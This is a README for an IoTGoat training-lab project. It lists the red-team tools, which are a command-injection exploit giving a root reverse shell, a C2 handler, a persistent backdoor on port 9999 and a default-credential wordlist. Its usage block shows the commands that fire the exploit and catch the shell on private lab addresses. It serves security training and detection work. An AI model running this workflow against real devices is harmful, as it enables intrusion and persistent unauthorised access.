# Custom scripts and artefacts

Four artefacts produced for the project. **All are for authorised use only, in
an isolated lab, against your own OWASP IoTGoat training device.** IoTGoat is
deliberately vulnerable; never point these at anything you do not own and have
permission to test. The exploit refuses to run against a non-private address
unless you explicitly assert ownership.

| File | Side | Purpose |
|------|------|---------|
| [`iotgoat_rce.py`](iotgoat_rce.py) | Red | Authenticated command-injection exploit (CWE-78) → root reverse shell |
| [`c2_handler.py`](c2_handler.py) | Red | Minimal C2 handler that catches the shell and logs the session |
| [`persistence_update`](persistence_update) | Red | OpenWrt init service installing a reboot-persistent backdoor on 9999 |
| [`iot_creds.txt`](iot_creds.txt) | Red | Custom IoT/Mirai default-credential wordlist for offline hash cracking |

The Blue Team artefact (the Suricata rule set) lives in
[`../detection/local.rules`](../detection/local.rules).

## Dependencies

- `iotgoat_rce.py` needs Python 3 and `requests` (`pip install requests`).
- `c2_handler.py` is pure standard-library Python 3.
- `persistence_update` is an OpenWrt `/etc/rc.common` init script (runs on the
  device, needs BusyBox `nc`).
- `iot_creds.txt` is a plain wordlist for John the Ripper / hashcat.

## Typical flow

```bash
# 1. catch the shell
python3 c2_handler.py --lhost 192.168.1.50 --lport 4444

# 2. (in another terminal) fire the exploit
python3 iotgoat_rce.py --target 192.168.1.1 --lhost 192.168.1.50 --lport 4444

# 3. once root, install persistence on the device, then later reconnect
python3 c2_handler.py --connect 192.168.1.1 --lport 9999
```

See the stage-by-stage write-ups in [`../red-team/`](../red-team/) for how each
artefact is used in context.
